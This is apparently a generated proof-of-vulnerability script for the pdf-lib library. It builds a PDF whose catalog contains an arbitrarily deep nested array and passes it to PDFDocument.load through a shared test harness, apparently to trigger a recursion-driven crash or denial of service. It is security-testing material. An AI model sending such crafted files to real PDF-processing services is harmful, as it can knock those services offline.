'use strict';
// PoV — generated. Uses the shared NPM harness (ttt/npm/pov-runner.js) located by walking up.
const path = require('path'), fs = require('fs');
function findRunner(d) { while (d !== path.dirname(d)) { const p = path.join(d, 'ttt', 'npm', 'pov-runner.js'); if (fs.existsSync(p)) return p; d = path.dirname(d); } throw new Error('ttt/npm/pov-runner.js not found'); }
const { run } = require(findRunner(__dirname));
const { PDFDocument } = require('pdf-lib');

const generate = d => { const n = Math.max(1, d); const nested = '[' + '['.repeat(n) + '0' + ']'.repeat(n) + ']'; return Buffer.from('%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R /X ' + nested + ' >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF'); };
function consume(data) { return PDFDocument.load(data, { updateMetadata: false }); }

run({ generate, consume });
